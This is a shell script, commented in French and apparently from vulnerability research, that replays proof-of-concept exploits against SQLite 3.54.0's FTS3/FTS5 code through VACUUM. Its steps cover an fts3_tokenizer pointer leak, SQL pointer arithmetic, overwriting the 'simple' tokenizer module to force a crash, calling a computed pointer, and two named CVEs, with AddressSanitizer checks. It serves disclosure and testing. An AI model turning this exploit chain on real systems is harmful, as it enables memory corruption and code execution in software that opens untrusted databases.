#!/bin/sh
# Rejoue les PoC de agents/sqlite-leak/ sur Linux x86_64 (SQLite 3.54.0).
#
# Prerequis (binaires non fournis) :
#   SQLITE354  CLI sqlite3 3.54.0 compile avec les options Apple-like
#              (ENABLE_FTS3/4/5, ENABLE_FTS3_TOKENIZER, SYSTEM_MALLOC, DQS=3, ...)
#   SIM        harnais src/probe/vacuum_probe.c + sqlite3.c 3.54.0 (mode run =
#              open READONLY + VACUUM main INTO, comme backupd)
#   SIM_ASAN   meme harnais compile avec -fsanitize=address (optionnel)
#
# Usage : SQLITE354=/tmp/sqlite-leak/sqlite3_354 SIM=/tmp/sqlite-leak/sim \
#         SIM_ASAN=/tmp/sqlite-leak/sim_asan sh run_local.sh
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
: "${SQLITE354:=sqlite3_354}"
: "${SIM:=sim}"
TMP=${TMPDIR:-/tmp}/sqlite-leak-pocs
mkdir -p "$TMP"

build() { # build <db> <sql>
  rm -f "$1"
  "$SQLITE354" "$1" < "$2" >/dev/null 2>&1
}

echo "== 1. leak fts3_tokenizer via VACUUM"
build "$TMP/leak1.db" "$HERE/leak_tokenizer_build.sql"
"$SIM" run "$TMP/leak1.db" "$TMP/leak1_out.db"
python3 - "$TMP/leak1_out.db" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
print("schema:", con.execute("SELECT type,name,rootpage FROM sqlite_schema ORDER BY rowid").fetchall())
print("pwn row (leak hex + vue=1):", con.execute("SELECT v FROM pwn").fetchall())
PY

echo "== 2. deux lignes sqlite_schema dans le meme VACUUM (etat Fts3Hash conserve)"
build "$TMP/leak2.db" "$HERE/leak2_two_rows_build.sql"
"$SIM" run "$TMP/leak2.db" "$TMP/leak2_out.db"
python3 - "$TMP/leak2_out.db" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
for t in ("p1", "p2"):
    print(t, con.execute(f'SELECT * FROM "{t}"').fetchall())
PY

echo "== 3. arithmetique de pointeur en SQL"
"$SQLITE354" :memory: < "$HERE/ptr_arith_plus_64.sql"

echo "== 4. ecrasement du module 'simple' + declenchement ft4 (crash attendu sur x86_64)"
build "$TMP/leak4.db" "$HERE/leak4_overwrite_simple_crash_build.sql"
"$SIM" run "$TMP/leak4.db" "$TMP/leak4_out.db"; echo "rc=$?"
echo "   controle sans la ligne rowid 21 (pwn2) :"
grep -v "VALUES(21" "$HERE/leak4_overwrite_simple_crash_build.sql" > "$TMP/leak4b.sql"
build "$TMP/leak4b.db" "$TMP/leak4b.sql"
"$SIM" run "$TMP/leak4b.db" "$TMP/leak4b_out.db"; echo "rc=$?"

echo "== 5. controle avec pointeur valide ('copy' = simple)"
build "$TMP/leak5.db" "$HERE/leak5_overwrite_simple_control_build.sql"
"$SIM" run "$TMP/leak5.db" "$TMP/leak5_out.db"
python3 - "$TMP/leak5_out.db" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
print("pwn2:", con.execute("SELECT c FROM pwn2").fetchall())
PY

echo "== 6. pointeur calcule (leak + 0x40) en SQL puis appele (rowid 20 -> 21)"
build "$TMP/leak6.db" "$HERE/leak6_computed_ptr_build.sql"
"$SIM" run "$TMP/leak6.db" "$TMP/leak6_out.db"
python3 - "$TMP/leak6_out.db" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
print("pwn1 (blob 8 o):", con.execute("SELECT a FROM pwn1").fetchall()[:1])
print("pwn2 (declencheur):", con.execute("SELECT c FROM pwn2").fetchall())
PY

echo "== 7. CVE-2026-154741 via VACUUM"
build "$TMP/leak741.db" "$HERE/cve_2026_154741_build.sql"
"$SIM" run "$TMP/leak741.db" "$TMP/leak741_out.db"
python3 - "$TMP/leak741_out.db" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
print("pwn (hex 48 o du corps):", con.execute("SELECT v FROM pwn").fetchall()[:1])
PY
if [ -n "${SIM_ASAN:-}" ]; then
  ASAN_OPTIONS=detect_leaks=0 "$SIM_ASAN" run "$TMP/leak741.db" "$TMP/leak741_asan.db" 2>&1 \
    | grep -E "ERROR: AddressSanitizer|READ of size|fts5HighlightAppend|execSql|sqlite3RunVacuum" | head -6
fi

echo "== 8. CVE-2026-152923 via VACUUM (une seule requete, p=1)"
build "$TMP/p923_leak.db" "$HERE/cve_2026_152923_vacuum_build.sql"
"$SIM" run "$TMP/p923_leak.db" "$TMP/p923_leak.out"
python3 - "$TMP/p923_leak.out" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
v = con.execute("SELECT v FROM pwn").fetchall()[0][0]
parts = v.split("|")
print("pwn.v: parts lens:", [len(x) for x in parts])
if len(parts) >= 3:
    b = bytes.fromhex(parts[2])
    print("highlight(): len", len(b), "head", repr(b[:60]), "tail", repr(b[-40:]))
PY
if [ -n "${SIM_ASAN:-}" ]; then
  ASAN_OPTIONS=detect_leaks=0 "$SIM_ASAN" run "$TMP/p923_leak.db" "$TMP/p923_leak_asan.db" 2>&1 \
    | grep -E "ERROR: AddressSanitizer|READ of size|sqlite3Fts5PoslistNext64|fts5HighlightFunction|sqlite3RunVacuum" | head -6
fi
echo "== 9. balayage p=0..5 (p923_loop.py)"
SQLITE354="$SQLITE354" SIM="$SIM" python3 "$HERE/p923_loop.py"
